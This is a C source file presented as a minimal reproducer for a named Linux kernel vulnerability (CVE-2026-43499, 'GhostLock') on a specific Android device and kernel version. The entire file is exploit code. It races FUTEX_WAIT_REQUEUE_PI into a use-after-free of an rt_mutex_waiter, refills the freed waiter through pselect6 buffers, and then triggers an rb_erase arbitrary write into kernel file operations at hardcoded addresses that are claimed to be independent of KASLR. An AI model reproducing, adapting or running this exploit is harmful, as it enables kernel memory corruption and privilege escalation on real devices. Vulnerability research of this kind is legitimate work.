/* Minimal GhostLock (CVE-2026-43499) reproducer for NOP-AN00 / 5.10.43.
 *
 * Only three things happen here:
 *   1. a futex-PI requeue deadlock (EDEADLK) frees the rt_mutex_waiter while
 *      ->pi_blocked_on still points at it,
 *   2. pselect stamps the freed waiter with our fake node,
 *   3. sched_setattr() walks the chain, which rb_erase()s that node and writes
 *      8 bytes to a chosen target.
 *
 * Every address below is the direct-map alias (PAGE_OFFSET | image_off), which
 * is KASLR-independent because the linear map does not move with the text
 * slide.  All logging is fsync'd so a panic still leaves the last line.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <time.h>
#include <unistd.h>

#define PAGE_OFF 0xffffff8000000000ULL
#define OFF_INIT_TASK 0x036f4980ULL
#define OFF_ASHMEM_MISC_FOPS 0x03b97708ULL

static uint64_t g_init_task;
static uint64_t g_target;

static void logmsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stdout, fmt, ap);
    va_end(ap);
    fflush(stdout);
    fsync(STDOUT_FILENO);
}

static long futex(uint32_t *uaddr, int op, uint32_t val, const struct timespec *to,
                  uint32_t *uaddr2, uint32_t val3) {
    return syscall(SYS_futex, uaddr, op, val, to, uaddr2, val3);
}

struct race {
    uint32_t lock_word;    /* futex the owner holds                     */
    uint32_t wait_word;    /* futex the waiter blocks on (requeued)     */
    int32_t waiter_tid;
    volatile int waiter_ready;
    volatile int owner_ready;
};

static struct race R;

static void pin_cpu(int cpu) {
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

static void *waiter_fn(void *arg) {
    (void) arg;
    struct timespec to;
    pin_cpu(5);
    R.waiter_tid = (int32_t) syscall(SYS_gettid);
    /* block on wait_word with a long timeout; the requeue will turn it into a
     * PI waiter on lock_word and then roll back with -EDEADLK */
    clock_gettime(CLOCK_MONOTONIC, &to);
    to.tv_sec += 30;
    R.waiter_ready = 1;
    long r = futex(&R.wait_word, FUTEX_WAIT_REQUEUE_PI, 0, &to, &R.lock_word, 0);
    logmsg("[*] waiter returned %ld errno=%d\n", r, errno);
    return NULL;
}

static void *owner_fn(void *arg) {
    (void) arg;
    struct timespec to = {.tv_sec = 0, .tv_nsec = 50000000};
    pin_cpu(4);
    long r = futex(&R.lock_word, FUTEX_LOCK_PI, 0, &to, NULL, 0);
    logmsg("[*] owner FUTEX_LOCK_PI ret=%ld errno=%d\n", r, errno);
    R.owner_ready = 1;
    for (;;) pause();          /* keep the lock: owner never releases */
    return NULL;
}

/* pselect stamping: global word index == waiter offset / 8 (app convention) */
static void stamp(int fd, uint64_t *words, int nwords, int nfds) {
    static uint8_t bufs[3][4096];
    memset(bufs, 0, sizeof(bufs));
    for (int i = 0; i < nwords; i++) {
        int g = i * 2;                     /* word i of the waiter */
        int set = g / 5, idx = g % 5;
        if (set > 2) continue;
        ((uint64_t *) bufs[set])[idx] = words[i];
    }
    fd_set *in = (fd_set *) bufs[0], *out = (fd_set *) bufs[1], *ex = (fd_set *) bufs[2];
    struct timeval tv = {.tv_sec = 0, .tv_usec = 200000};
    long r = syscall(SYS_pselect6, nfds, in, out, ex, &tv, NULL);
    logmsg("[*] pselect ret=%ld errno=%d\n", r, errno);
}

int main(void) {
    pin_cpu(4);
    setvbuf(stdout, NULL, _IONBF, 0);

    g_init_task = PAGE_OFF | OFF_INIT_TASK;
    g_target = PAGE_OFF | OFF_ASHMEM_MISC_FOPS;
    logmsg("[*] init_task alias=0x%llx target alias=0x%llx\n",
           (unsigned long long) g_init_task, (unsigned long long) g_target);

    uint8_t *page = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE,
                         MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    if (page == MAP_FAILED) { logmsg("[!] mmap failed\n"); return 1; }
    memset(page, 0, 0x4000);
    uint64_t page_va = (uint64_t) page;
    /* the direct-map address of this page is what the kernel will dereference;
     * we only know the *virtual* one here, so run without the fake page: the
     * waiter's task/lock point at init_task instead. */
    uint64_t fake_lock = g_init_task;   /* placeholder, replaced below */

    pthread_t w, o;
    R.lock_word = 0;
    R.wait_word = 0;

    pthread_create(&o, NULL, owner_fn, NULL);
    while (!R.owner_ready) usleep(1000);
    pthread_create(&w, NULL, waiter_fn, NULL);
    while (!R.waiter_ready) usleep(1000);
    usleep(20000);

    logmsg("[*] requeue: waiter_tid=%d\n", R.waiter_tid);
    long rq = futex(&R.wait_word, FUTEX_CMP_REQUEUE_PI, 1, (const struct timespec *) 1,
                    &R.lock_word, 0);
    logmsg("[*] CMP_REQUEUE_PI ret=%ld errno=%d\n", rq, errno);

    /* stamp: rb_parent_color = target-8, rb_right = write value, rb_left = 0 */
    uint64_t words[8];
    words[0] = g_target - 8;   /* tree.rb_parent_color -> parent = target-8 */
    words[1] = 0;              /* tree.rb_right                          */
    words[2] = 0;              /* tree.rb_left                           */
    words[3] = g_target - 8;   /* pi_tree.rb_parent_color                */
    words[4] = 0;
    words[5] = 0;
    words[6] = g_init_task;    /* waiter->task                           */
    words[7] = fake_lock;      /* waiter->lock                           */
    (void) page_va;
    stamp(0, words, 8, 320);

    /* drive the PI chain on the stale waiter */
    struct sched_attr {
        uint32_t size, sched_policy;
        int32_t sched_nice;
        uint32_t sched_priority, sched_flags;
    } attr = {.size = sizeof(attr), .sched_policy = SCHED_OTHER, .sched_nice = 5};
    long sr = syscall(SYS_sched_setattr, R.waiter_tid, &attr, 0);
    logmsg("[*] sched_setattr ret=%ld errno=%d\n", sr, errno);
    logmsg("[*] survived; ashmem fops slot should be rewritten\n");
    return 0;
}
